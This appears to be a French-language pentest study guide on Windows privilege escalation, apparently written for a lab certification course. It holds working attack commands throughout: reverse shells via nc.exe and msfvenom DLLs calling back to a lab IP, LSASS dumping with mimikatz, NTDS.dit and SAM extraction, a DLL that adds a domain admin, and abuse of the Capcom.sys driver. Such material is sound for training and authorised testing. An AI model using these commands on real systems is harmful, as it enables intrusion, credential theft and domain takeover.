---
title: "Escalade de privilège Windows"
date: 2026-11-23T10:00:00+01:00
draft: false
tags: ["pentest", "CPTS"]
categories: ["Pentest"]
summary: "Dans n'importe quelle situation, que ce soit dans notre vie de tous les jours ou au cours d'un projet tel qu'un test d'intrusion réseau, il est toujours…"
showToc: true
tocOpen: true
---

##  Conscience situationnelle

Dans n'importe quelle situation, que ce soit dans notre vie de tous les jours ou au cours d'un projet tel qu'un test d'intrusion réseau, il est toujours important de nous orienter dans l'espace et le temps.

### Informations sur le réseau

La collecte d'informations sur le réseau est une partie cruciale de notre énumération. Nous pourrions découvrir que l'hôte est à double interface réseau (dual-homed) et que sa compromission pourrait nous permettre de nous déplacer latéralement vers une autre partie du réseau à laquelle nous ne pouvions pas accéder auparavant. Le terme « dual-homed » signifie que l'hôte ou le serveur appartient à deux ou plusieurs réseaux différents et, dans la plupart des cas, dispose de plusieurs interfaces réseau virtuelles ou physiques.

#### Interface(s), Adresse(s) IP, Informations DNS

```bash
ipconfig /all
```

#### Table ARP

```bash
arp -a 
```

#### Table de routage

```
route print 
```

### Énumération des protections

La plupart des environnements modernes disposent d'une sorte de service d'antivirus ou de détection et réponse des points de terminaison (EDR - Endpoint Detection and Response) pour surveiller, alerter et bloquer les menaces de manière proactive.

#### Vérifier l'état de Windows Defender

```Powershell
Get-MpComputerStatus
```

#### Lister les règles AppLocker

```powershell
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
```

#### Tester la stratégie AppLocker

```powershell
Get-AppLockerPolicy -Local | Test-AppLockerPolicy -path C:\Windows\System32\cmd.exe -User Everyone
```

## Énumération Initiale 

Lors d'une évaluation, nous pouvons obtenir un shell à faibles privilèges sur un hôte Windows (joint à un domaine ou non) et avoir besoin de réaliser une élévation de privilèges (privilege escalation) pour étendre notre accès. 

### Points de Données Clés

OS name : Connaître le type d'OS Windows (poste de travail ou serveur) et le niveau (Windows 7 ou 10, Server 2008, 2012, 2016, 2019, etc.) 

Version : Comme pour la version de l'OS, il peut exister des exploits publics qui ciblent une vulnérabilité dans une version spécifique de Windows.

Running Services : Il est important de savoir quels services sont en cours d'exécution sur l'hôte, en particulier ceux qui s'exécutent en tant que NT AUTHORITY\SYSTEM ou avec un compte de niveau administrateur. 

### Informations Système

#### Tasklist

```cmd
tasklist /svc

# pour avoir les informations du service qui tourne a un port precis 

tasklist /FI "PID eq 2192"
```

#### Afficher Toutes les Variables d'Environnement

```
set 
```

#### Afficher les Informations de Configuration Détaillées 

```
systeminfo
```

#### Correctifs et Mises à Jour

Si systeminfo n'affiche pas les correctifs, il est possible de les interroger avec WMI en utilisant le binaire WMI-Command avec QFE (Quick Fix Engineering) pour afficher les correctifs.

```
wmic qfe
```

Nous pouvons également le faire avec PowerShell en utilisant la cmdlet


```
Get-HotFix | ft -AutoSize
```

#### Programmes Installés

WMI peut également être utilisé pour afficher les logiciels installés. Ces informations peuvent souvent nous guider vers des exploits difficiles à trouver. 

```
wmic product get name
```

Nous pouvons, bien sûr, faire cela avec PowerShell également en utilisant la cmdlet

```
Get-WmiObject -Class Win32_Product |  select Name, Version
```

#### Afficher les Processus en Cours d'Exécution

La commande netstat affichera les connexions TCP et UDP actives, ce qui nous donnera une meilleure idée des services en écoute sur quel(s) port(s), à la fois localement et accessibles de l'extérieur.

```
netstat -ano
```

#### Utilisateurs Connectés

```
query user
```

#### Utilisateur Actuel

```
echo %USERNAME%
```

#### Privilèges de l'Utilisateur Actuel

```
whoami /priv

whoami /groups

```

#### Obtenir Tous les Utilisateurs

```
net user
```

#### Obtenir Tous les Groupes 

```
net localgroup
```

#### Détails sur un Groupe

```
net localgroup administrators
```

#### Obtenir la Politique de Mot de Passe et d'Autres Informations sur les Comptes

```
net accounts
```

## Communiquer avec les Processus

L'un des meilleurs endroits où chercher des possibilités d'élévation de privilèges (privilege escalation) sont les processus en cours d'exécution sur le système. 

### Énumération des Services Réseau
#### Plus sur les Canaux Nommés

Les canaux sont utilisés pour la communication entre deux applications ou processus utilisant la mémoire partagée.

https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipes

Nous pouvons utiliser l'outil PipeList de la suite Sysinternals pour énumérer les instances de canaux nommés.

#### Lister les Canaux Nommés avec Pipelist

```
pipelist.exe /accepteula
```

#### Lister les Canaux Nommés avec PowerShell

```
gci \\.\pipe\
```

#### Examiner les Permissions du Canal Nommé LSASS

```
accesschk.exe /accepteula \\.\Pipe\lsass -v
```

# Privilège utilisateur Windows
## Aperçu des privilèges Windows
### SeImpersonate et SeAssignPrimaryToken

Connexion avec MSSQLClient.py

```
mssqlclient.py username@IP -windows-auth

/usr/bin/impacket-mssqlclient sql_dev@10.129.139.107 -windows-aut

```

Activation de xp_cmdshell

```
SQL> enable_xp_cmdshell
SQL> RECONFIGURE

```

Confirmation de l'accès

```
SQL> xp_cmdshell whoami

# Vérification des privilèges du compte

SQL> xp_cmdshell whoami /priv

```

La commande ==whoami /priv== confirme que SeImpersonatePrivilege est listé. Ce privilège peut être utilisé pour usurper l'identité d'un compte privilégié tel que NT AUTHORITY\SYSTEM.
 JuicyPotato peut être utilisé pour exploiter les privilèges SeImpersonate ou SeAssignPrimaryToken via un abus de réflexion DCOM/NTLM.
 
#### Élévation de privilèges avec JuicyPotato

```
SQL> xp_cmdshell c:\tools\JuicyPotato.exe -l 53375 -p c:\windows\system32\cmd.exe -a "/c c:\tools\nc.exe 10.10.14.3 8443 -e cmd.exe" -t *
```

Récupération d'un shell SYSTEM

#### PrintSpoofer et RoguePotato

```
SQL> xp_cmdshell c:\tools\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.14.3 8443 -e cmd"
```

###  SeDebugPrivilege 

Nous pouvons utiliser ProcDump de la suite SysInternals pour exploiter ce privilège et vider la mémoire d'un processus.

```
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```


L'opération réussit, et nous pouvons charger ce fichier dans Mimikatz en utilisant la commande sekurlsa::minidump. Après avoir exécuté la commande sekurlsa::logonPasswords, nous obtenons le hachage NTLM du compte administrateur local connecté localement.

Note : Il est toujours judicieux de taper "log" avant d'exécuter des commandes dans "Mimikatz" ; de cette façon, la sortie de toutes les commandes sera enregistrée dans un fichier ".txt".

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords

```

#### Exécution de Code à Distance en tant que SYSTEM

https://github.com/decoder-it/psgetsystem

## SeTakeOwnershipPrivilege

Le privilège SeTakeOwnershipPrivilege accorde à un utilisateur la capacité de prendre possession de n'importe quel « objet sécurisable », c'est-à-dire les objets Active Directory, les fichiers/dossiers NTFS, les imprimantes, les clés de registre, les services et les processus. 

### Activer SeTakeOwnershipPrivilege

https://www.leeholmes.com/adjusting-token-privileges-in-powershell/
https://medium.com/@markmotig/enable-all-token-privileges-a7d21b1a4a77

```
Import-Module .\Enable-Privilege.ps1
.\EnableAllTokenPrivs.ps1
```

#### Choisir un fichier cible

Ensuite, choisissez un fichier cible et confirmez son propriétaire actuel.

```
Get-ChildItem -Path 'C:\Department Shares\Private\IT\cred.txt' | Select Fullname,LastWriteTime,Attributes,@{Name="Owner";Expression={ (Get-Acl $_.FullName).Owner }}
```

#### Vérifier la propriété du fichier

Nous pouvons voir que le propriétaire n'est pas affiché, ce qui signifie que nous n'avons probablement pas assez d'autorisations sur l'objet pour voir ces détails.

```
cmd /c dir /q 'C:\Department Shares\Private\IT'
```

#### Prendre possession du fichier
Nous pouvons maintenant utiliser le binaire Windows takeown pour changer la propriété du fichier.

```
takeown /f 'C:\Department Shares\Private\IT\cred.txt'
```

#### Confirmer le changement de propriétaire

```
Get-ChildItem -Path 'C:\Department Shares\Private\IT\cred.txt' | select name,directory, @{Name="Owner";Expression={(Get-ACL $_.Fullname).Owner}}
```

##### Modifier l'ACL du fichier

Accordons à notre utilisateur tous les privilèges sur le fichier cible.

```
icacls 'C:\Department Shares\Private\IT\cred.txt' /grant htb-student:F
```


## Groupes intégrés de Windows

### Opérateurs de sauvegarde

Après avoir atterri sur une machine, nous pouvons utiliser la commande whoami /groups pour afficher nos appartenances aux groupes actuels. 

https://github.com/giuliano108/SeBackupPrivilege

Importation des bibliothèques

```
 Import-Module .\SeBackupPrivilegeUtils.dll
 Import-Module .\SeBackupPrivilegeCmdLets.dll
```

Vérification que SeBackupPrivilege est activé

Vérifions si SeBackupPrivilege est activé en invoquant la cmdlet whoami /priv ou Get-SeBackupPrivilege. Si le privilège est désactivé, nous pouvons l'activer avec Set-SeBackupPrivilege.

```
Get-SeBackupPrivilege
```

Activation de SeBackupPrivilege

```
 Set-SeBackupPrivilege
 Get-SeBackupPrivilege
```

Copie d'un fichier protégé

```
Copy-FileSeBackupPrivilege 'C:\Confidential\2021 Contract.txt.txt' .\Contract.txt
```

### Attaquer un Contrôleur de Domaine - Copier NTDS.dit

Comme le fichier NTDS.dit est verrouillé par défaut, nous pouvons utiliser l'utilitaire Windows diskshadow pour créer un cliché instantané (shadow copy) du lecteur C et l'exposer en tant que lecteur E.

```
diskshadow.exe

DISKSHADOW> set verbose on
DISKSHADOW> set metadata C:\Windows\Temp\meta.cab
DISKSHADOW> set context clientaccessible
DISKSHADOW> set context persistent
DISKSHADOW> begin backup
DISKSHADOW> add volume C: alias cdrive
DISKSHADOW> create
DISKSHADOW> expose %cdrive% E:
DISKSHADOW> end backup
DISKSHADOW> exit
```

Copie locale de NTDS.dit

```
Copy-FileSeBackupPrivilege E:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Sauvegarde des ruches de registre SAM et SYSTEM

```
reg save HKLM\SYSTEM SYSTEM.SAV

reg save HKLM\SAM SAM.SAV
```

Extraction des informations d'identification de NTDS.dit

```
Import-Module .\DSInternals.psd1
$key = Get-BootKey -SystemHivePath .\SYSTEM
Get-ADDBAccount -DistinguishedName 'CN=administrator,CN=users,DC=inlanefreight,DC=local' -DBPath .\ntds.dit -BootKey $key
```

Extraction des hashs avec SecretsDump

```
secretsdump.py -ntds ntds.dit -system SYSTEM -hashes lmhash:nthash LOCAL
```

#### Copie de fichiers avec Robocopy

```
 robocopy /B E:\Windows\NTDS .\ntds ntds.dit
```

## Lecteurs du journal d'événements

Vérification de l'appartenance au groupe

```
net localgroup "Event Log Readers"
```

Recherche dans les journaux de sécurité avec wevtutil

```
wevtutil qe Security /rd:true /f:text | Select-String "/user"

wevtutil qe Security /rd:true /f:text /r:share01 /u:julie.clay /p:Welcome1 | findstr "/user"

```

Note : La recherche dans le journal d'événements Security avec Get-WinEvent nécessite un accès administrateur ou des autorisations ajustées sur la clé de registre **HKLM\System\CurrentControlSet\Services\Eventlog\Security.** La simple appartenance au groupe Event Log Readers n'est pas suffisante.

Recherche dans les journaux de sécurité avec Get-WinEvent

```
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'} | Select-Object @{name='CommandLine';expression={ $_.Properties[8].Value }}
```

## DnsAdmins

Le service DNS de Windows prend en charge des plugins personnalisés et peut appeler des fonctions à partir de ceux-ci pour résoudre les requêtes de nom qui ne sont pas dans le périmètre des zones DNS hébergées localement.

### Exploiter l'accès DnsAdmins

Génération de la DLL malveillante

Nous pouvons générer une DLL malveillante pour ajouter un utilisateur au groupe domain admins en utilisant msfvenom.

```
msfvenom -p windows/x64/exec cmd='net group "domain admins" netadm /add /domain' -f dll -o adduser.dll
```

Démarrage du serveur HTTP local

```
python3 -m http.server 7777
wget "http://10.10.14.3:7777/adduser.dll" -outfile "adduser.dll"
```

Chargement de la DLL en tant qu'utilisateur non privilégié

```
dnscmd.exe /config /serverlevelplugindll C:\Users\netadm\Desktop\adduser.dll
```


Chargement de la DLL en tant que membre de DnsAdmins

```
Get-ADGroupMember -Identity DnsAdmins
```

Trouver le SID de l'utilisateur

```
wmic useraccount where name="netadm" get sid
```

Une fois que nous avons le SID de l'utilisateur, nous pouvons utiliser la commande sc pour vérifier les permissions sur le service.

```
sc.exe sdshow DNS
# arret du service DNS
sc stop dns

# Démarrage du service DNS 
sc start dns
```

Confirmation de l'appartenance au groupe

```
net group "Domain Admins" /dom
```

## Nettoyage

Confirmation de l'ajout de la clé de registre

La première étape consiste à confirmer que la clé de registre ServerLevelPluginDll existe.

```
reg query \\10.129.43.9\HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters
```

Suppression de la clé de registre

```
reg delete \\10.129.43.9\HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters  /v ServerLevelPluginDll
```

Redémarrage du service DNS

```
sc.exe start dns
#Vérification de l'état du service DNS
sc query dns
```

### Opérateurs d'impression

Il est bien connu que le pilote Capcom.sys contient une fonctionnalité permettant à n'importe quel utilisateur d'exécuter du shellcode avec les privilèges SYSTEM. 

 Nous pouvons utiliser cet outil pour charger le pilote.

https://raw.githubusercontent.com/3gstudent/Homework-of-C-Language/master/EnableSeLoadDriverPrivilege.cpp

Téléchargez-le localement et modifiez-le, en y collant les inclusions ci-dessous.

```
#include <windows.h>
#include <assert.h>
#include <winternl.h>
#include <sddl.h>
#include <stdio.h>
#include "tchar.h"
```


Compilation avec cl.exe

```
cl /DUNICODE /D_UNICODE EnableSeLoadDriverPrivilege.cpp
```

Ensuite, téléchargez le pilote Capcom.sys depuis ce lien et enregistrez-le dans C:\temp

https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys

```
reg add HKCU\System\CurrentControlSet\CAPCOM /v ImagePath /t REG_SZ /d "\??\C:\Tools\Capcom.sys"
```

#### Automatisation des étapes

Nous pouvons utiliser un outil tel que EoPLoadDriver pour automatiser le processus d'activation du privilège, de création de la clé de registre et d'exécution de NTLoadDriver pour charger le pilote.

https://github.com/TarlogicSecurity/EoPLoadDriver/

```
EoPLoadDriver.exe System\CurrentControlSet\Capcom c:\Tools\Capcom.sys
```

Nous exécuterions ensuite **ExploitCapcom.exe** pour obtenir un shell SYSTEM ou lancer notre binaire personnalisé.

### Opérateurs de serveur

Le groupe Opérateurs de serveur (Server Operators) permet à ses membres d'administrer des serveurs Windows sans nécessiter l'attribution des privilèges d'Admin du domaine (Domain Admin). 

Interroger le service AppReadiness

```
sc qc AppReadiness
```

Vérifier les permissions du service avec PsService

```
c:\Tools\PsService.exe security AppReadiness
```

Vérifier l'appartenance au groupe des administrateurs locaux

```
net localgroup Administrators
```


### Contrôle de compte d'utilisateur

https://learn.microsoft.com/en-us/windows/security/application-security/application-control/user-account-control/how-it-works

Confirmation de l'appartenance au groupe Administrateur

```
net localgroup administrators
```

Confirmation de l'activation de l'UAC

```
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA
```

Vérification du niveau de l'UAC

```
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin
```

Vérification de la version de Windows

```
[environment]::OSVersion.Version

```

https://en.wikipedia.org/wiki/Windows_10_version_history

Génération de la DLL malveillante srrstr.dll

```
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.3 LPORT=8443 -f dll > srrstr.dll
```


```
curl http://10.10.14.3:8080/srrstr.dll -O "C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dll"
```

Test de la connexion

```
rundll32 shell32.dll,Control_RunDLL C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dll
```


### Permissions faibles

Nous pouvons utiliser SharpUp de la suite d'outils GhostPack pour rechercher les binaires de service souffrant d'ACL (Listes de Contrôle d'Accès) faibles.

```
.\SharpUp.exe audit
```

Vérifier les permissions avec icacls

```
icacls "C:\Program Files (x86)\PCProtect\SecurityService.exe"
```

Remplacer le binaire du service

```
cmd /c copy /Y SecurityService.exe "C:\Program Files (x86)\PCProtect\SecurityService.exe"

sc start SecurityService

```


### Exploits de Noyau

https://msrc.microsoft.com/update-guide/vulnerability


contourner les policy

https://www.netspi.com/blog/technical-blog/network-penetration-testing/15-ways-to-bypass-the-powershell-execution-policy/

### Services Vulnérables

Énumération des Programmes Installés

```
wmic product get name
```

Énumération des Ports Locaux

```
netstat -ano | findstr 6064
```

Énumération de l'ID de Processus

```
get-process -Id 3324
```

### Chasse aux identifiants

Fichiers de configuration d'applications

```
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml
```

```
gc 'C:\Users\htb-student\AppData\Local\Google\Chrome\User Data\Default\Custom Dictionary.txt' | Select-String password
```











https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/windows-commands